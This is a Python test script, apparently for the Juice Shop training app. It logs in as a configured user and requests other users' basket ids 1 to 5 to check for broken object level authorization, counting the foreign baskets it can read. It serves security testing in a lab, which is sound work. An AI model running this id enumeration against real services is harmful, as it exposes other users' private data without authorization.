#!/usr/bin/env python3
"""
juice_challenge_02_bola_basket.py — Broken Object Level Access on baskets.

A legitimate user logs in and views their OWN basket (baseline). Then, using
the same valid session, we request OTHER users' basket ids (1..N). If the API
returns 200 with foreign basket contents, that's a BOLA — the "Broken Object
Level Authorization" detection pattern.
Run: python3 juice_challenge_02_bola_basket.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="BOLA on other users' baskets")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    u = jc.known_users(cfg)[0]

    token = jc.login(base, u["email"], u["password"], jc.consumer_headers(802), tout)
    if not token:
        print("login failed, skipping")
        return
    hdrs = jc.auth_headers(token)

    own = jc.get_user_id(base, token, tout)
    print(f"authenticated as {u['email']} (own basket id = {own})")

    if own:
        r = requests.get(f"{base}/rest/basket/{own}", headers=hdrs, timeout=tout)
        print(f"baseline  GET /rest/basket/{own} (own)      -> HTTP {r.status_code}")

    exposed = 0
    for i in range(1, 6):
        if i == own:
            continue
        r = requests.get(f"{base}/rest/basket/{i}", headers=hdrs, timeout=tout)
        foreign = r.status_code == 200 and i != own
        if foreign:
            exposed += 1
        print(f"bola      GET /rest/basket/{i} (foreign)  -> HTTP {r.status_code} {'[EXPOSED]' if foreign else ''}")

    print(f"\nDone — {exposed} foreign basket(s) exposed to a non-owner token.")


if __name__ == "__main__":
    main()
